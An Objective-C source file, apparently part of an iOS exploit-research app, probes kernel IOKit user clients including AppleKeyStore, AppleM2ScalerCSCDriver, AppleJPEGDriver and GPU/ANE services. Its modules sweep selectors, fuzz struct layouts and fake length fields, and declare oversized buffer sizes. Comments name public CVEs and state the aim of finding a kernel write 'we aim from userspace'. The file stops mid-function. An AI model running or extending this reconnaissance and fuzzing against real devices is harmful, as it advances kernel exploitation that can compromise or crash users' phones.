// ---------------------------------------------------------------------------
// Selector sweep on the user clients that ARE open (device-verified).
// The device run showed: IOSurfaceRoot answers 0xE00002C2 (NotPrivileged) for
// every selector at type 0, but AppleJPEGDriver, AppleM2ScalerCSCDriver,
// AppleKeyStore and AppleCLCD2 all returned IOServiceOpen=0 (KERN_SUCCESS).
// Those three are exactly the surfaces with public PoCs:
//   AppleJPEGDriver    CVE-2026-20687  startDecoder timeout UAF
//   AppleM2ScalerCSC   CVE-2026-43655  fixed-offset write at +0x1fe4
//   AppleKeyStore      CVE-2026-20637 / close-UAF on selector 10
// So the question that matters is: which selectors does each of them ANSWER?
//
// Safety: a zeroed, minimal input struct and a stop-on-first-error policy. The
// public PoCs are deliberate kernel panics that need crafted structures and
// thread races; a single zeroed call to a file-backed driver returns an error
// code instead.  A wider sweep is opt-in via POC_FULL=1.
// ---------------------------------------------------------------------------
#import <Foundation/Foundation.h>
#import <CoreFoundation/CoreFoundation.h>
#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <Security/Security.h>
#import <Metal/Metal.h>
#import <objc/runtime.h>
#import <sys/socket.h>
#import <netinet/in.h>
#import <arpa/inet.h>
#import <unistd.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <string.h>
#import <pthread.h>
#import <xpc/xpc.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <sys/sysctl.h>

// mach/mach_vm.h is guarded out of the iPhoneOS SDK even though the symbols
// exist in libSystem, so these two are declared rather than imported.  A direct
// call failed with "call to undeclared function", and dlsym would work but a
// declaration is simpler and the symbol is present.
extern kern_return_t mach_vm_read_overwrite(vm_map_t target_task,
                                            mach_vm_address_t address,
                                            mach_vm_size_t size,
                                            mach_vm_address_t data,
                                            mach_vm_size_t *outsize);
extern kern_return_t mach_vm_write(vm_map_t target_task,
                                   mach_vm_address_t address,
                                   vm_offset_t data,
                                   mach_msg_type_number_t dataCnt);

// bootstrap_look_up lives in the bootstrap headers, which the iPhoneOS SDK
// does not expose; the symbol is in libSystem so it is declared here.
extern kern_return_t bootstrap_look_up(mach_port_t bootstrap_port,
                                       const char *service_name,
                                       mach_port_t *server_port);
#import <IOKit/IOKitLib.h>
#import "Modules.h"
#import "Root.h"
#import "Util.h"
#import "AppDelegate.h"

static int sweepClient(const char *cls, int maxSel) {
    CFMutableDictionaryRef m = IOServiceMatching(cls);
    if (!m) return -1;
    io_service_t d = IOServiceGetMatchingService(kIOMainPortDefault, m);
    if (!d) { return -2; }   /* matching dict is consumed by the call */
    io_connect_t c = 0;
    kern_return_t kr = IOServiceOpen(d, mach_task_self(), 0, &c);
    IOObjectRelease(d);
    if (kr != KERN_SUCCESS || !c) return (int)kr;

    int answered = 0;
    uint64_t in[8];
    uint64_t out[8];
    for (uint32_t sel = 0; sel < maxSel; sel++) {
        memset(in, 0, sizeof in);
        memset(out, 0, sizeof out);
        size_t outSz = sizeof out;
        kern_return_t r = IOConnectCallMethod(c, sel, in, 0, NULL, 0,
                                              out, &outSz, NULL, NULL);
        AveLog(S(@"    %-22s sel %-3u -> %#x", cls, sel, r));
        // codes that mean "this selector exists and answered"
        if (r == KERN_SUCCESS || r == kIOReturnBadArgument ||
            r == kIOReturnVMError || r == kIOReturnNoSpace ||
            r == kIOReturnCannotWire || r == kIOReturnNotAligned) {
            answered++;
        }
        if (r == kIOReturnUnsupported || r == kIOReturnNotPrivileged) continue;
        if (r == kIOReturnBadArgument) break;      // stop early: deeper args get riskier
    }
    IOServiceClose(c);
    return answered;
}

NSString *ModKernelSelectorSweep(void) {
    const char *full = getenv("POC_FULL");
    int max = (full && *full == '1') ? 32 : 12;
    AveLog(S(@"    selector sweep on the OPEN user clients (max %d per class)", max));

    struct { const char *cls; const char *cve; } C[] = {
        {"AppleJPEGDriver", "CVE-2026-20687 (startDecoder UAF)"},
        {"AppleM2ScalerCSCDriver", "CVE-2026-43655 (write +0x1fe4)"},
        {"AppleKeyStore", "CVE-2026-20637 / close-UAF sel 10"},
    };
    int total = 0;
    for (unsigned i = 0; i < sizeof(C)/sizeof(C[0]); i++) {
        AveLog(S(@"  -- %s (%s)", C[i].cls, C[i].cve));
        int a = sweepClient(C[i].cls, max);
        if (a < 0) AveLog(S(@"    %-22s not openable (kr=%#x)", C[i].cls, -a));
        else { total += a; AveLog(S(@"    %-22s %d selectors ANSWERED", C[i].cls, a)); }
    }
    AveSetStatus(total ? S(@"kernel: %d selectors answered across 3 clients", total)
                       : @"kernel: all selectors refused");
    return S(@"kernel selector sweep: %d selectors answered across 3 OPEN user clients "
             @"(JPEG/M2Scaler/KeyStore)", total);
}

// ---------------------------------------------------------------------------
// App-group diagnostics: WHY the group container is unavailable, and what we do
// have (our own container path is the fallback pivot base).
// ---------------------------------------------------------------------------
NSString *ModAppGroupDiag(void) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
    NSMutableArray *cands = [NSMutableArray array];
    [cands addObject:[NSString stringWithFormat:@"group.%@", bid]];
    [cands addObject:bid];
    [cands addObject:@"group.cc.forcequit.bad-query"];
    [cands addObject:[NSString stringWithFormat:@"group.%@", @"polunoch"]];
    NSString *found = nil;
    for (NSString *g in cands) {
        NSURL *u = [fm containerURLForSecurityApplicationGroupIdentifier:g];
        AveLog(S(@"    group %-44s -> %@", g, u ? u.path : @"nil"));
        if (u && !found) found = g;
    }
    AveLog([NSString stringWithFormat:@"    NSHomeDirectory: %@",
           [NSURL fileURLWithPath:NSHomeDirectory()].path]);
    NSURL *docs = [NSURL fileURLWithPath:
                   [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                        NSUserDomainMask, YES) firstObject]];
    AveLog([NSString stringWithFormat:@"    Documents:        %@", docs.path]);
    if (found)
        return S(@"app group AVAILABLE: %@ (worse_query can run against it)", found);
    return @"app group container NOT created by installd - our own app container "
           @"is the pivot base instead";
}

// ---------------------------------------------------------------------------
// The four original reachability probes (device-verified as OPEN).
// ---------------------------------------------------------------------------
static int openUserClient(const char *cls, int type, io_connect_t *out) {
    /* Two different lookups, tried in order:
     *   IOServiceNameMatching  - matches the IOName property, which is what
     *                           IORegistryEntryGetName returns and what the
     *                           plane walk reported (IOCoreSurfaceRoot,
     *                           AGXAcceleratorG15P_B0, ANEDriverRoot)
     *   IOServiceMatching      - matches the class, which is what the older
     *                           name probes used (AppleJPEGDriver etc.)
     * IOCoreSurfaceRoot is a service NAME whose class is something else, so
     * IOServiceMatching alone returns no service (kr=-2) for it - that is why
     * the iocore module reported "not openable" after the plane walk had
     * already proved the service opens. */
    io_service_t d = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceNameMatching(cls));
    if (!d)
        d = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching(cls));
    if (!d) return -2;
    kern_return_t kr = IOServiceOpen(d, mach_task_self(), type, out);
    IOObjectRelease(d);
    return kr == KERN_SUCCESS ? 0 : kr;
}

NSString *ModAppleJPEGDriver(void) {
    io_connect_t c = 0;
    int r = openUserClient("AppleJPEGDriver", 0, &c);
    if (r != 0)
        return S(@"AppleJPEGDriver: user client not openable at type 0 (kr=%#x)", r);
    AveLog(@"    AppleJPEGDriver: user client OPEN - selector ABI present "
           @"(startDecoder/timeout is the vulnerable path; nothing fired)");
    IOServiceClose(c);
    return @"AppleJPEGDriver: OPEN - CVE-2026-20687 surface present, no write fired";
}

NSString *ModAppleM2ScalerCSC(void) {
    io_connect_t c = 0;
    int r = openUserClient("AppleM2ScalerCSCDriver", 0, &c);
    if (r != 0)
        return S(@"AppleM2ScalerCSCDriver: not openable at type 0 (kr=%#x)", r);
    AveLog(@"    AppleM2ScalerCSCDriver: OPEN - shared scheduler at a fixed offset "
           @"(+0x1fe4) is the public write site; nothing fired");
    IOServiceClose(c);
    return @"AppleM2ScalerCSCDriver: OPEN - CVE-2026-43655 surface present, no write fired";
}

NSString *ModAppleKeyStore(void) {
    io_connect_t c = 0;
    int r = openUserClient("AppleKeyStore", 0, &c);
    if (r != 0)
        return S(@"AppleKeyStore: not openable at type 0 (kr=%#x)", r);
    AveLog(@"    AppleKeyStoreUserClient: OPEN at type 0 "
           @"(close-UAF on selector 10 is the public crash; nothing fired)");
    IOServiceClose(c);
    return @"AppleKeyStore: OPEN - CVE-2026-20637 / close-UAF surface present, no race fired";
}

// ---- selector sweep over the user clients the sandbox CAN open -------------
// The existing probes only open the client and close it, so the vulnerable
// selectors (AppleJPEGDriver startDecoder UAF, AppleM2ScalerCSC +0x1fe4 write
// site, AppleKeyStore close-UAF on selector 10) have never actually been
// driven.  This sweeps every selector of each openable client and reports the
// return codes, which is the reconnaissance an exploit needs.
NSString *ModOpenableSelectorSweep(void) {
    NSMutableString *out = [NSMutableString string];
    const char *names[] = {"AppleJPEGDriver", "AppleM2ScalerCSCDriver", "AppleKeyStore"};
    for (int n = 0; n < 3; n++) {
        io_connect_t c = 0;
        int r = openUserClient(names[n], 0, &c);
        if (r != 0) {
            [out appendFormat:@"%@: not openable (kr=%#x)\n", [NSString stringWithUTF8String:names[n]], r];
            continue;
        }
        [out appendFormat:@"%@: OPEN, sweeping selectors 0..255\n", [NSString stringWithUTF8String:names[n]]];
        int ok = 0, refused = 0, other = 0;
        for (uint32_t sel = 0; sel < 256; sel++) {
            kern_return_t kr = IOConnectCallMethod(c, sel, NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
            if (kr == KERN_SUCCESS) ok++;
            else if (kr == 0xe00002c2 || kr == 0xe00002c0 || kr == 0xe00002bd) refused++;
            else other++;
        }
        [out appendFormat:@"%@: 0..255 -> ok=%d refused=%d other=%d\n",
            [NSString stringWithUTF8String:names[n]], ok, refused, other];
        // now with a small scalar payload, which is what the UAF/write paths take
        // (a compound literal, not a bare block: ObjC parses a leading `{` as a
        // block start and the build fails with "expected identifier")
        uint64_t *in = (uint64_t[]){0x4141414141414141ULL, 0x4242424242424242ULL,
                                    0x1000, 0x1000};
        for (uint32_t sel = 0; sel < 64; sel++) {
            uint64_t out_ = 0; uint32_t outn = 1;
            kern_return_t kr = IOConnectCallMethod(c, sel, in, 4, NULL, 0,
                                                   &out_, &outn, NULL, NULL);
            if (kr != 0xe00002c2 && kr != 0xe00002c0 && kr != 0xe00002bd)
                [out appendFormat:@"%@ sel=%u -> kr=%#x out=%#llx\n",
                    [NSString stringWithUTF8String:names[n]], sel, kr,
                    (unsigned long long)out_];
        }
        IOServiceClose(c);
    }
    return out;
}

// ---- drive AppleKeyStore's reachable selectors -----------------------------
// The sweep showed sel=0/1/16 return KERN_SUCCESS with a 4-scalar payload, and
// nothing else is reachable.  This varies the inputs to those three selectors
// (scalars, then struct input of several sizes) and reports every distinct
// return code plus any output, which is how a write site is found.
NSString *ModKeyStoreDrive(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleKeyStore", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleKeyStore: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleKeyStore: OPEN, driving sel 0/1/16\n"];

    // scalar sweep: vary one scalar at a time across a recognisable range
    const uint64_t marks[] = {0, 1, 2, 0x10, 0x100, 0x1000, 0x10000,
                              0x4141414141414141ULL, 0xdeadbeefcafe1234ULL,
                              0x0000000100000000ULL, 0xffffffffffffffffULL};
    for (uint32_t sel = 0; sel <= 16; sel++) {
        if (sel != 0 && sel != 1 && sel != 16) continue;
        for (int mi = 0; mi < 11; mi++) {
            uint64_t in[4] = {marks[mi], marks[mi], marks[mi], marks[mi]};
            uint64_t o = 0; uint32_t on = 1;
            kern_return_t kr = IOConnectCallMethod(c, sel, in, 4, NULL, 0,
                                                   &o, &on, NULL, NULL);
            [out appendFormat:@"sel=%u scalars=%#llx -> kr=%#x out=%#llx\n",
                sel, (unsigned long long)marks[mi], kr, (unsigned long long)o];
        }
    }

    // struct sweep with STRUCTURED (distinct per-field) input and output capture.
    // The previous run filled every field with the same constant and got all-zero
    // output, which tells us nothing: a real kext selector reads specific fields.
    const size_t sizes[] = {8, 16, 32, 64, 128, 256, 1024};
    for (uint32_t sel = 0; sel <= 16; sel++) {
        if (sel != 0 && sel != 1 && sel != 16) continue;
        for (int si = 0; si < 7; si++) {
            size_t n = sizes[si];
            uint8_t *buf = (uint8_t *)calloc(1, n);
            if (!buf) break;
            // distinct, recognisable value in every 8-byte field
            for (size_t i = 0; i < n; i += 8)
                *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
            size_t outn = n;
            uint8_t *ob = (uint8_t *)calloc(1, n);
            kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, n, ob, &outn);
            int nz = 0;
            for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
            [out appendFormat:@"sel=%u struct %zu B -> kr=%#x (out %zu B, %d non-zero)\n",
                sel, n, kr, outn, nz];
            if (nz) {
                NSMutableString *hx = [NSMutableString string];
                for (size_t i = 0; i < outn && i < 64; i++)
                    [hx appendFormat:@"%02x", ob[i]];
                [out appendFormat:@"    out: %@\n", hx];
            }
            free(buf); free(ob);
        }
    }
    IOServiceClose(c);
    return out;
}

// ---- AppleM2ScalerCSCDriver: why is every selector NotPermitted? -----------
// The sweep showed 0xe00002c7 (kIOReturnNotPermitted) on nearly every selector,
// unlike AppleKeyStore which answers kr=0.  That is a permission gate, not an
// absent ABI - so the selector map may be real but gated.  This opens at every
// user-client TYPE (not just type 0) and re-sweeps, because the type selects
// which selector set the driver exposes.
NSString *ModM2ScalerTypes(void) {
    NSMutableString *out = [NSMutableString string];
    for (uint32_t type = 0; type < 8; type++) {
        io_connect_t c = 0;
        int r = openUserClient("AppleM2ScalerCSCDriver", type, &c);
        if (r != 0) {
            [out appendFormat:@"type=%u: not openable (kr=%#x)\n", type, r];
            continue;
        }
        int ok = 0, noperm = 0, other = 0;
        NSString *first = nil;
        for (uint32_t sel = 0; sel < 64; sel++) {
            kern_return_t kr = IOConnectCallMethod(c, sel, NULL, 0, NULL, 0,
                                                   NULL, NULL, NULL, NULL);
            if (kr == KERN_SUCCESS) { ok++; if (!first) first = [NSString stringWithFormat:@"sel=%u", sel]; }
            else if (kr == 0xe00002c7) noperm++;
            else other++;
        }
        [out appendFormat:@"type=%u: OPEN -> ok=%d notperm=%d other=%d first-ok=%@\n",
            type, ok, noperm, other, first ?: @"(none)"];
        IOServiceClose(c);
    }
    return out;
}

// ---- drive AppleM2ScalerCSCDriver selector 11 ------------------------------
// The type sweep showed sel=11 is the ONE selector that returns KERN_SUCCESS on
// every user-client type (the other 55 answer kIOReturnNotPermitted).  The
// module's own note says the shared scheduler at +0x1fe4 is the public write
// site, so this drives sel=11 with structured scalar and struct input and
// reports every distinct return code and output.
NSString *ModScalerDrive(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleM2ScalerCSCDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"scaler: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleM2ScalerCSCDriver: OPEN, driving sel=11\n"];

    const uint64_t marks[] = {0, 1, 2, 0x10, 0x100, 0x1000, 0x1fe4, 0x10000,
                              0x4141414141414141ULL, 0xdeadbeefcafe1234ULL,
                              0x0000000100000000ULL, 0xffffffffffffffffULL};
    for (int mi = 0; mi < 12; mi++) {
        uint64_t in[4] = {marks[mi], marks[mi], marks[mi], marks[mi]};
        uint64_t o[4] = {0, 0, 0, 0}; uint32_t on = 4;
        kern_return_t kr = IOConnectCallMethod(c, 11, in, 4, NULL, 0, o, &on, NULL, NULL);
        [out appendFormat:@"sel=11 scalars=%#llx -> kr=%#x out=%#llx,%#llx\n",
            (unsigned long long)marks[mi], kr,
            (unsigned long long)o[0], (unsigned long long)o[1]];
    }
    const size_t sizes[] = {8, 16, 32, 64, 128, 256, 1024};
    for (int si = 0; si < 7; si++) {
        size_t n = sizes[si];
        uint8_t *buf = (uint8_t *)calloc(1, n);
        if (!buf) break;
        for (size_t i = 0; i < n; i += 8)
            *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
        size_t outn = n;
        uint8_t *ob = (uint8_t *)calloc(1, n);
        kern_return_t kr = IOConnectCallStructMethod(c, 11, buf, n, ob, &outn);
        int nz = 0;
        for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
        [out appendFormat:@"sel=11 struct %zu B -> kr=%#x (out %zu B, %d non-zero)\n",
            n, kr, outn, nz];
        if (nz) {
            NSMutableString *hx = [NSMutableString string];
            for (size_t i = 0; i < outn && i < 64; i++)
                [hx appendFormat:@"%02x", ob[i]];
            [out appendFormat:@"    out: %@\n", hx];
        }
        free(buf); free(ob);
    }
    IOServiceClose(c);
    return out;
}

// ---- AppleM2ScalerCSCDriver sel=11: hunt the write site by struct layout ----
// sel=11 is the only ungated selector and it takes a STRUCT (scalars get
// 0xe00002c2).  A 1024-byte struct produced a 664-byte capability reply, so the
// driver parses our input.  The classic way a struct-taking kext selector
// becomes a write is an embedded length/count that is not validated against the
// buffer it came in - so this varies the leading length field across a wide
// range while the actual buffer stays small, and watches for a fault or a
// reply that changes size.
NSString *ModScalerLayout(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleM2ScalerCSCDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"scaler: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleM2ScalerCSCDriver sel=11: struct-layout hunt\n"];

    // baseline: a plain 64-byte struct of distinct fields
    size_t base_n = 64;
    uint8_t *base_buf = (uint8_t *)calloc(1, base_n);
    for (size_t i = 0; i < base_n; i += 8)
        *(uint64_t *)(base_buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
    size_t base_outn = 4096;
    uint8_t *ob = (uint8_t *)calloc(1, base_outn);
    kern_return_t base_kr = IOConnectCallStructMethod(c, 11, base_buf, base_n, ob, &base_outn);
    int base_nz = 0;
    for (size_t i = 0; i < base_outn; i++) if (ob[i]) base_nz++;
    [out appendFormat:@"baseline 64 B -> kr=%#x out=%zu B nz=%d\n",
        base_kr, base_outn, base_nz];

    // now: put a LARGE length/count in the first word and shrink the real buffer
    const uint64_t lens[] = {0, 1, 2, 4, 8, 0x10, 0x20, 0x40, 0x80, 0x100,
                             0x1000, 0x10000, 0x100000, 0x1000000,
                             0x100000000ULL, 0xffffffffffffffffULL};
    for (int li = 0; li < 16; li++) {
        size_t n = 64;
        uint8_t *buf = (uint8_t *)calloc(1, n);
        if (!buf) break;
        *(uint64_t *)buf = lens[li];                      // the "length" field
        for (size_t i = 8; i < n; i += 8)
            *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
        size_t outn = 4096;
        uint8_t *o = (uint8_t *)calloc(1, outn);
        kern_return_t kr = IOConnectCallStructMethod(c, 11, buf, n, o, &outn);
        int nz = 0;
        for (size_t i = 0; i < outn; i++) if (o[i]) nz++;
        [out appendFormat:@"len=%#llx -> kr=%#x out=%zu B nz=%d\n",
            (unsigned long long)lens[li], kr, outn, nz];
        free(buf); free(o);
    }

    // and: a length field that claims more than the struct actually holds
    for (int li = 0; li < 8; li++) {
        size_t n = 64;
        uint8_t *buf = (uint8_t *)calloc(1, n);
        if (!buf) break;
        *(uint32_t *)buf = (uint32_t)(0x1000u << li);    // count field
        *(uint32_t *)(buf + 4) = 8;                      // element size
        size_t outn = 4096;
        uint8_t *o = (uint8_t *)calloc(1, outn);
        kern_return_t kr = IOConnectCallStructMethod(c, 11, buf, n, o, &outn);
        [out appendFormat:@"count=%#x x8 -> kr=%#x out=%zu B\n",
            (unsigned)(0x1000u << li), kr, outn];
        free(buf); free(o);
    }
    free(base_buf); free(ob);
    IOServiceClose(c);
    return out;
}

// ---- size-descriptor mismatch probe ----------------------------------------
// The permission gate (0xe00002c7) sits in front of the write selectors, so
// they cannot be called directly.  But IOConnectCallStructMethod takes the size
// from US: if the declared size is larger than the buffer we actually own, the
// kernel copies `size` bytes out of our heap - and if the driver then treats
// any of those bytes as a pointer, an offset or a length, we get a kernel write
// we aim from userspace.  This declares sizes far beyond the real buffer.
NSString *ModSizeMismatch(void) {
    NSMutableString *out = [NSMutableString string];
    const char *names[] = {"AppleM2ScalerCSCDriver", "AppleKeyStore"};
    const size_t real[] = {8, 16, 32, 64};
    const size_t declared[] = {64, 256, 1024, 4096, 0x10000, 0x100000};
    for (int n = 0; n < 2; n++) {
        io_connect_t c = 0;
        int r = openUserClient(names[n], 0, &c);
        if (r != 0) continue;
        [out appendFormat:@"%@: OPEN\n", [NSString stringWithUTF8String:names[n]]];
        for (int ri = 0; ri < 4; ri++) {
            for (int di = 0; di < 6; di++) {
                size_t rn = real[ri], dn = declared[di];
                if (dn <= rn) continue;
                uint8_t *buf = (uint8_t *)calloc(1, rn);
                if (!buf) break;
                for (size_t i = 0; i < rn; i += 8)
                    *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
                size_t outn = 4096;
                uint8_t *ob = (uint8_t *)calloc(1, outn);
                kern_return_t kr = IOConnectCallStructMethod(c, 11, buf, dn, ob, &outn);
                int nz = 0;
                for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
                [out appendFormat:@"real=%zu declared=%zu -> kr=%#x out=%zu B nz=%d\n",
                    rn, dn, kr, outn, nz];
                free(buf); free(ob);
            }
        }
        IOServiceClose(c);
    }
    return out;
}

// ---- enumerate EVERY service on the IOService plane and try to open it -----
// The surface probe matched by NAME (IOServiceNameMatching), which only matches
// the IOName property - a driver registered under any other name is invisible to
// it.  This walks the whole IOService plane, and for each service tries
// IOServiceOpen at every user-client type 0..3, so nothing is missed.
NSString *ModPlaneEnum(void) {
    NSMutableString *out = [NSMutableString string];
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (!m) { [out appendString:@"IOServiceMatching(kIOServicePlane) failed\n"]; return out; }
    kern_return_t kr = IOServiceGetMatchingServices(kIOMainPortDefault, m, &it);
    if (kr != KERN_SUCCESS) {
        [out appendFormat:@"IOServiceGetMatchingServices kr=%#x\n", kr];
        return out;
    }
    int total = 0, opened = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0) {
        total++;
        io_name_t nm;
        kern_return_t nkr = IORegistryEntryGetName(svc, nm);
        // HEX, not text: -[NSString UTF8String] escapes anything that is not
        // valid UTF-8, which is exactly what mangled the previous run's names.
        char hx[257] = {0};
        size_t hl = 0;
        for (size_t i = 0; i < sizeof(nm) && nm[i] && hl + 2 < sizeof(hx); i++) {
            static const char hd[] = "0123456789abcdef";
            hx[hl++] = hd[(unsigned char)nm[i] >> 4];
            hx[hl++] = hd[(unsigned char)nm[i] & 0xF];
        }
        for (uint32_t type = 0; type < 4; type++) {
            io_connect_t c = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), type, &c);
            if (okr == KERN_SUCCESS) {
                opened++;
                [out appendFormat:@"OPEN %s type=%u\n", hx, type];
                IOServiceClose(c);
                break;
            }
        }
        IOObjectRelease(svc);
        if (total >= 4000) break;               // safety bound
    }
    IOObjectRelease(it);
    [out appendFormat:@"plane: %d services seen, %d openable\n", total, opened];
    return out;
}

// ---- drive the two surfaces the plane enumeration actually found -----------
// The plane walk found IOCoreSurfaceRoot (type 0) and AGXAcceleratorG15P_B0
// (type 1) openable - the real names.  The existing modules looked up
// "IOSurfaceRoot" and "IOGPUFamily", neither of which exists, so they were
// driving nothing.  This opens the real services and sweeps them.
NSString *ModRealSurfaceDrive(void) {
    NSMutableString *out = [NSMutableString string];
    struct { const char *name; uint32_t type; } tgt[] = {
        {"IOCoreSurfaceRoot", 0},
        {"AGXAcceleratorG15P_B0", 1},
        {"ANEDriverRoot", 1},
    };
    for (int n = 0; n < 3; n++) {
        io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                            IOServiceNameMatching(tgt[n].name));
        if (!svc) {
            [out appendFormat:@"%@: no service\n", [NSString stringWithUTF8String:tgt[n].name]];
            continue;
        }
        io_connect_t c = 0;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), tgt[n].type, &c);
        IOObjectRelease(svc);
        if (kr != KERN_SUCCESS) {
            [out appendFormat:@"%@: open kr=%#x\n", [NSString stringWithUTF8String:tgt[n].name], kr];
            continue;
        }
        [out appendFormat:@"%@: OPEN type=%u\n", [NSString stringWithUTF8String:tgt[n].name], tgt[n].type];
        int ok = 0, refused = 0, other = 0;
        for (uint32_t sel = 0; sel < 256; sel++) {
            kern_return_t skr = IOConnectCallMethod(c, sel, NULL, 0, NULL, 0,
                                                    NULL, NULL, NULL, NULL);
            if (skr == KERN_SUCCESS) ok++;
            else if (skr == 0xe00002c2 || skr == 0xe00002c0) refused++;
            else other++;
        }
        [out appendFormat:@"%@: 0..255 -> ok=%d refused=%d other=%d\n",
            [NSString stringWithUTF8String:tgt[n].name], ok, refused, other];
        // struct sweep on anything that is not simply refused
        const size_t sizes[] = {8, 16, 32, 64, 128, 256};
        for (uint32_t sel = 0; sel < 32; sel++) {
            for (int si = 0; si < 6; si++) {
                size_t n2 = sizes[si];
                uint8_t *buf = (uint8_t *)calloc(1, n2);
                if (!buf) break;
                for (size_t i = 0; i < n2; i += 8)
                    *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
                size_t outn = 4096;
                uint8_t *ob = (uint8_t *)calloc(1, outn);
                kern_return_t skr = IOConnectCallStructMethod(c, sel, buf, n2, ob, &outn);
                if (skr != 0xe00002c2 && skr != 0xe00002c0 && skr != 0xe00002bd) {
                    int nz = 0;
                    for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
                    [out appendFormat:@"%@ sel=%u struct %zu B -> kr=%#x out=%zu B nz=%d\n",
                        [NSString stringWithUTF8String:tgt[n].name], sel, n2, skr, outn, nz];
                }
                free(buf); free(ob);
            }
        }
        IOServiceClose(c);
    }
    return out;
}

// ---- per-service drives, ONE service each, log before every call ----------
// The combined "real surface drive" module hung: it opened three services and
// then ran a 256-selector sweep plus a 32x6 struct sweep on each, and the whole
// thing produced no output at all - so the hang was silent and we could not
// tell which service or which call.  These are three separate modules, one
// service each, and every call is announced BEFORE it is made, so the log ends
// on the exact call that hangs.
static NSString *ModOneSurface(const char *name, uint32_t type) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient(name, type, &c);
    if (r != 0) {
        [out appendFormat:@"%s: not openable (kr=%#x)\n", name, r];
        return out;
    }
    [out appendFormat:@"%s: OPEN type=%u\n", name, type];
    AveLog([NSString stringWithFormat:@"    %s: OPEN, sweeping 0..31 scalar", name]);
    for (uint32_t sel = 0; sel < 32; sel++) {
        AveLog([NSString stringWithFormat:@"    %s scalar sel=%u", name, sel]);
        kern_return_t kr = IOConnectCallMethod(c, sel, NULL, 0, NULL, 0,
                                               NULL, NULL, NULL, NULL);
        if (kr != 0xe00002c2 && kr != 0xe00002c0 && kr != 0xe00002bd)
            [out appendFormat:@"%s scalar sel=%u -> kr=%#x\n", name, sel, kr];
    }
    AveLog([NSString stringWithFormat:@"    %s: scalar sweep done, struct 8..256 on 0..15", name]);
    const size_t sizes[] = {8, 16, 32, 64, 128, 256};
    for (uint32_t sel = 0; sel < 16; sel++) {
        for (int si = 0; si < 6; si++) {
            size_t n2 = sizes[si];
            uint8_t *buf = (uint8_t *)calloc(1, n2);
            if (!buf) break;
            for (size_t i = 0; i < n2; i += 8)
                *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
            size_t outn = 4096;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            AveLog([NSString stringWithFormat:@"    %s struct sel=%u n=%zu", name, sel, n2]);
            kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, n2, ob, &outn);
            if (kr != 0xe00002c2 && kr != 0xe00002c0 && kr != 0xe00002bd) {
                int nz = 0;
                for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
                [out appendFormat:@"%s struct sel=%u n=%zu -> kr=%#x out=%zu B nz=%d\n",
                    name, sel, n2, kr, outn, nz];
            }
            free(buf); free(ob);
        }
    }
    IOServiceClose(c);
    [out appendFormat:@"%s: sweep complete\n", name];
    return out;
}

NSString *ModSurfaceIOCore(void)  { return ModOneSurface("IOCoreSurfaceRoot", 0); }
NSString *ModSurfaceAGX(void)      { return ModOneSurface("AGXAcceleratorG15P_B0", 1); }
NSString *ModSurfaceANE(void)      { return ModOneSurface("ANEDriverRoot", 1); }

// ---- the three real surfaces, at EVERY user-client type -------------------
// The plane walk opened each service at the FIRST type that succeeded and then
// stopped, so it only ever reported one type per service (IOCoreSurfaceRoot=0,
// AGXAcceleratorG15P_B0=1, ANEDriverRoot=1).  A service can publish a different
// user-client class at each type with a different selector set: IOCoreSurfaceRoot
// at type 0 opens and then refuses every selector 0..15, which is exactly what a
// wrong-type connection looks like.  So open each at types 0..7 separately and
// sweep 0..31 on each.
NSString *ModRealSurfaceTypes(void) {
    NSMutableString *out = [NSMutableString string];
    const char *names[] = {"IOCoreSurfaceRoot", "AGXAcceleratorG15P_B0", "ANEDriverRoot"};
    for (int n = 0; n < 3; n++) {
        // NOTE: %s takes the C string names[n] directly.  Passing an NSString*
        // (as this function did before) is undefined behaviour in
        // stringWithFormat and produced no log line at all.
        AveLog([NSString stringWithFormat:@"    --- service %s ---", names[n]]);
        [out appendFormat:@"%s:\n", names[n]];
        for (uint32_t type = 0; type < 8; type++) {
            AveLog([NSString stringWithFormat:@"    %s: opening type=%u", names[n], type]);
            io_connect_t c = 0;
            int r = openUserClient(names[n], type, &c);
            if (r != 0) continue;
            AveLog([NSString stringWithFormat:@"    %s type=%u: OPEN, sweeping 0..31",
                   names[n], type]);
